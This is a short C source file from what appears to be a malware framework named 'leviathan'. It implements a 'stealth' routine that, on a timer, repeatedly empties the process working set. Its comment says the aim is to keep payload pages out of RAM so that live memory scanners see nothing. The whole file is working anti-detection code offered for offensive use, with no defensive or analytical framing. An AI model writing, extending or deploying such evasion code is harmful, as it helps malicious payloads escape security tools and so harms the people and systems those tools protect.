#include "../include/leviathan.h"
/*
 * working_set_purge.c — keep payload pages paged out so live RAM
 * scanners see nothing. ProcessEmptyWorkingSet + SetProcessWorking
 * SetSize(-1,-1) on a timer.
 */
typedef NTSTATUS(NTAPI*pNtSetInformationProcess)(HANDLE,u32,PVOID,ULONG);
typedef void(WINAPI*pEmptyWorkingSet)(HANDLE);
static HANDLE lv_purge_q=0;
static VOID CALLBACK lv_purge_tick(PVOID c,BOOLEAN f){
 HANDLE h=(HANDLE)(-1);
 SetProcessWorkingSetSize(h,(SIZE_T)-1,(SIZE_T)-1);
 HMODULE psapi=LoadLibraryA("psapi.dll");
 if(psapi){pEmptyWorkingSet ews=(pEmptyWorkingSet)GetProcAddress(psapi,"EmptyWorkingSet");
  if(ews)ews(h);}
}
void lv_stealth5_working_set_purge(u32 interval_ms){
 CreateTimerQueueTimer(&lv_purge_q,0,lv_purge_tick,0,0,interval_ms,0x20);
}
